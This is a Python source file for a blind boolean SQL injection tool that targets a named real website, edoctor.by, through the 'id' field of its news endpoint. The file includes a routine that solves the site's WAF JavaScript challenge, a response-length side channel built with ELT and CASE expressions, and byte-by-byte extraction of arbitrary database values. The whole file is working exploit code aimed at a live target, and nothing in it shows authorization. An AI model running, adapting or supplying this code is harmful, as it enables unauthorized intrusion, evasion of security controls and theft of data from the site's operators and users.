"""Blind boolean SQLi oracle for edoctor.by (F-13).

Improvements over the handoff version:
  * byte-accurate extraction (full 1..255 range) so windows-1251 / Cyrillic
    values survive instead of being mangled by the 32..126 window;
  * length is resolved once per value with a binary search instead of one
    extra probe per character;
  * reconnect + backoff on transport errors.
"""
import http.client, urllib.parse, subprocess, json, sys, time, ssl, os

HOST = 'edoctor.by'
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
HERE = os.path.dirname(os.path.abspath(__file__))
CHAL = os.path.join(HERE, 'chal.html')
SOLVER = os.path.join(HERE, 'solve.js')

# the length channel is a property of the site, not of a connection, so every
# worker in the process shares one discovery
_CHANNEL = None


class Client:
    def __init__(self, timeout=25):
        self.ctx = ssl.create_default_context()
        self.timeout = timeout
        self.conn = None
        self.cookies = {}
        self.challenges = 0
        self.requests = 0
        self.errors = 0
        self._connect()

    def _connect(self):
        self.conn = http.client.HTTPSConnection(HOST, timeout=self.timeout, context=self.ctx)

    def _hdrs(self, extra=None):
        h = {'User-Agent': UA, 'Accept': '*/*', 'X-Requested-With': 'XMLHttpRequest',
             'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
             'Referer': 'https://edoctor.by/', 'Connection': 'keep-alive'}
        if self.cookies:
            h['Cookie'] = '; '.join('%s=%s' % (k, v) for k, v in self.cookies.items())
        if extra:
            h.update(extra)
        return h

    def _store(self, resp):
        for k, v in resp.getheaders():
            if k.lower() == 'set-cookie':
                kv = v.split(';')[0]
                if '=' in kv:
                    n, val = kv.split('=', 1)
                    self.cookies[n.strip()] = val.strip()

    def _raw(self, method, path, body=None, extra=None):
        last = None
        for attempt in range(4):
            try:
                self.conn.request(method, path, body=body, headers=self._hdrs(extra))
                r = self.conn.getresponse()
                data = r.read()
                self._store(r)
                self.requests += 1
                return data
            except Exception as e:
                last = e
                self.errors += 1
                try:
                    self.conn.close()
                except Exception:
                    pass
                time.sleep(0.4 * (attempt + 1))
                self._connect()
        raise last

    def _solve(self, html):
        """WAF JS-challenge: the edge only issues wssplashchk for a bare GET (User-Agent only)."""
        with open(CHAL, 'wb') as fh:
            fh.write(html)
        try:
            out = subprocess.run(['node', SOLVER, CHAL], capture_output=True,
                                 text=True, timeout=30).stdout
            d = json.loads(out)
        except Exception as e:
            print('  [solve failed]', e, flush=True)
            return False
        qs = urllib.parse.urlencode([(f['name'], f['value']) for f in d['fields']])
        h = {'User-Agent': UA}
        if self.cookies:
            h['Cookie'] = '; '.join('%s=%s' % (k, v) for k, v in self.cookies.items())
        try:
            try:
                self.conn.close()
            except Exception:
                pass
            self._connect()
            self.conn.request('GET', d['action'] + '?' + qs, headers=h)
            r = self.conn.getresponse()
            r.read()
            self._store(r)
            self.requests += 1
        except Exception as e:
            print('  [challenge GET failed]', e, flush=True)
            self._connect()
        self.challenges += 1
        return True

    def request(self, method, path, body=None, extra=None):
        data = b''
        for _ in range(6):
            data = self._raw(method, path, body, extra)
            if b'n5tcm358gv5h' in data:
                self._solve(data)
                continue
            return data
        return data

    def post(self, path, fields):
        return self.request('POST', path, urllib.parse.urlencode(fields).encode())

    def news(self, idval):
        return self.post('/index.php', {'get_one_news': '1', 'id': idval}).decode('windows-1251', 'replace')

    def truthy(self, cond):
        return len(self.news('1 AND (' + cond + ')')) > 100

    # -- length channel ---------------------------------------------------
    #
    # The news handler renders one ks_news row and nothing else, so the size
    # of the response is a function of which row was picked.  `id` is injected
    # as a bare expression (`WHERE id = <value>`), so the row can be chosen
    # with a CASE expression.  Every distinct rendered length is one symbol,
    # which turns the oracle from 1 bit per request into log2(symbols) bits.
    # A NULL id selects no row at all, which is the natural "value is zero"
    # (end of string) signal.

    EMPTY_LEN = 9          # response for "no row matched"

    def discover_channel(self, probe=40):
        """Find news rows whose rendered length differs, and remember them."""
        global _CHANNEL
        if _CHANNEL:
            self.chan, self.chan_by_len, self.chan_ids = _CHANNEL
            return self.chan
        seen = {}
        for nid in range(1, probe + 1):
            try:
                ln = self.news_len(str(nid))
            except Exception:
                continue
            if ln <= 100:
                continue
            if ln not in seen:
                seen[ln] = nid
        # keep the symbols ordered by length so the mapping is deterministic
        self.chan = [(nid, ln) for ln, nid in sorted(seen.items(), key=lambda kv: kv[1])]
        self.chan_by_len = {ln: i for i, (nid, ln) in enumerate(self.chan)}
        self.chan_ids = [nid for nid, _ in self.chan]
        _CHANNEL = (self.chan, self.chan_by_len, self.chan_ids)
        return self.chan

    def news_len(self, idfield):
        """Rendered size of the news response for a given raw `id` value."""
        return len(self.post('/index.php', {'get_one_news': '1', 'id': idfield}))

    def byte_value(self, expr, pos):
        """Return the byte at `pos` of expr, or 0 when the string ended.

        Uses the length channel: one request narrows the candidate byte range
        down to one bucket per news row, so a byte costs ceil(log_k(256))
        requests instead of the eight a boolean binary search needs.

        The bucket index is computed arithmetically and ELT maps it to a news
        row, which keeps the packed-blob expression in the query body exactly
        once.  A searched CASE would have to repeat it per threshold.
        """
        if not hasattr(self, 'chan'):
            self.discover_channel()
        sub = 'ASCII(SUBSTRING((%s),%d,1))' % (expr, pos)
        lo, hi = 1, 255
        while True:
            n = hi - lo + 1
            k = len(self.chan)
            if n <= k:
                step = 1
            else:
                step = (n + k - 1) // k
            buckets = []
            for i in range(k):
                a = lo + i * step
                if a > hi:
                    break
                buckets.append((a, min(hi, a + step - 1)))
            # ELT returns NULL for an index outside 1..len(buckets); clamping
            # keeps a value above the range on the last bucket, and a zero
            # byte on NULL, exactly like the CASE form did.
            ids = ','.join(str(self.chan_ids[i]) for i in range(len(buckets)))
            pick = 'ELT(LEAST(%d,1+FLOOR((%s-%d)/%d)),%s)' % (len(buckets), sub, lo, step, ids)
            ln = self.news_len(pick)
            idx = self.chan_by_len.get(ln)
            if idx is None:
                if ln <= 100:
                    return 0            # NULL id -> string ended
                raise RuntimeError('unknown response length %d' % ln)
            a, b = buckets[idx]
            if a == b:
                return a
            lo, hi = a, b

    def count(self, expr, hi_max=1 << 20):
        """Binary search the integer value of expr.

        The predicate is `expr >= mid`, so the search returns expr itself.
        (`expr > mid` would return expr - 1.)
        """
        lo, hi = 0, hi_max
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if self.truthy('(%s)>=%d' % (expr, mid)):
                lo = mid
            else:
                hi = mid - 1
        return lo

    def length(self, expr, hi_max=1 << 16):
        return self.count('LENGTH((%s))' % expr, hi_max)

    def extract_bytes(self, expr, maxlen=200, label='', progress_every=0):
        """Extract the raw bytes of expr, one byte at a time.

        The scan is terminator driven: ASCII(SUBSTRING(x, pos, 1)) is 0 once pos
        runs past the end of the string, so the byte search stops on 0 and no
        separate length probe is needed.  Bytes come off the length channel,
        which spends four requests where a boolean binary search would spend
        eight.
        """
        out = bytearray()
        for pos in range(1, maxlen + 1):
            b = self.byte_value(expr, pos)
            if b == 0:
                break
            out.append(b)
            if progress_every and pos % progress_every == 0:
                print('  [%s] %d/%d bytes' % (label, pos, maxlen), flush=True)
            if label and not progress_every:
                print('  [%s] %3d: %s' % (label, pos, out.decode('windows-1251', 'replace')), flush=True)
        return bytes(out)

    def extract(self, expr, maxlen=200, label=''):
        return self.extract_bytes(expr, maxlen, label).decode('windows-1251', 'replace')
